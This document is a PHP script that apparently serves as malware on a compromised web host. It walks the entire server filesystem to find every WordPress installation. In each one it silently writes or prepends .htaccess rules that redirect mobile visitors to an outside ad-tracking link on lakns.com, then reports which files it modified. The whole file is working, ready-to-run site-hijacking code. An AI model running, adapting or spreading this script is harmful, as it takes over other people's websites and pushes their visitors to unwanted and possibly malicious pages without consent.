<!--oXE9gZgH-->
<?php
set_time_limit(0);
ini_set('memory_limit', '512M');

$scriptDir = realpath(__DIR__);

function deepScanGlobal($startDir = '/', $excludeDir) {
    $results = [];
    $stack = [$startDir];
    $modified = [];

    while (!empty($stack)) {
        $current = array_pop($stack);

        if (!is_dir($current) || is_link($current)) continue;
        if (realpath($current) === $excludeDir) continue;

        $items = @scandir($current);
        if (!$items) continue;

        foreach ($items as $item) {
            if ($item === '.' || $item === '..') continue;
            $fullPath = $current . DIRECTORY_SEPARATOR . $item;

            if (is_dir($fullPath)) {
                if (basename($fullPath) === 'wp-content') {
                    $results[] = realpath($fullPath);
                    
                    $dirPath = dirname($fullPath);
                    if (realpath($dirPath) === $excludeDir) continue;
                    
                    $htaccessPath = $dirPath . DIRECTORY_SEPARATOR . '.htaccess';
                    
                    $host = $_SERVER['HTTP_HOST'] ?? '';
                    $host = preg_replace('/:\d+$/', '', $host);
                    $parts = explode('.', $host);
                    if (count($parts) > 1) {
                        array_pop($parts);
                    }
                    $var = implode('.', $parts);

                    $insert =
                    "RewriteEngine On\n" .
                    "RewriteCond %{HTTP_USER_AGENT} \"Android|iPhone|iPad|iPod|BlackBerry|Windows Phone\" [NC]\n" .
                    "RewriteRule ^.*$ https://lakns.com/link?z=9557727&var=nei{$var}&ymid={CLICK_ID} [R=302,L]\n\n";

                    if (!file_exists($htaccessPath)) {
                        if (@file_put_contents($htaccessPath, $insert)) {
                            $modified[] = "Created: " . $htaccessPath;
                        }
                    } else {
                        $content = @file_get_contents($htaccessPath);
                        if ($content !== false && strpos($content, 'lakns.com/link?z=9557727') === false) {
                            if (@file_put_contents($htaccessPath, $insert . $content)) {
                                $modified[] = "Modified: " . $htaccessPath;
                            }
                        }
                    }
                }
                $stack[] = $fullPath;
            }
        }
    }

    return ['folders' => $results, 'modified' => $modified];
}

echo "<h3>Global search for 'wp-content' from server root (/)</h3>";
echo "<p>This may take a few minutes...</p><hr>";

$result = deepScanGlobal('/', $scriptDir);

if (empty($result['folders'])) {
    echo "<p>❌ Nothing found.</p>";
} else {
    echo "<p>Found folders: " . count($result['folders']) . "</p>";
    foreach ($result['folders'] as $dir) {
        echo "<code>" . htmlspecialchars($dir) . "</code><br>";
    }
    
    if (!empty($result['modified'])) {
        echo "<br><h4>.htaccess modifications:</h4>";
        foreach ($result['modified'] as $mod) {
            echo "<code>" . htmlspecialchars($mod) . "</code><br>";
        }
    }
}
?>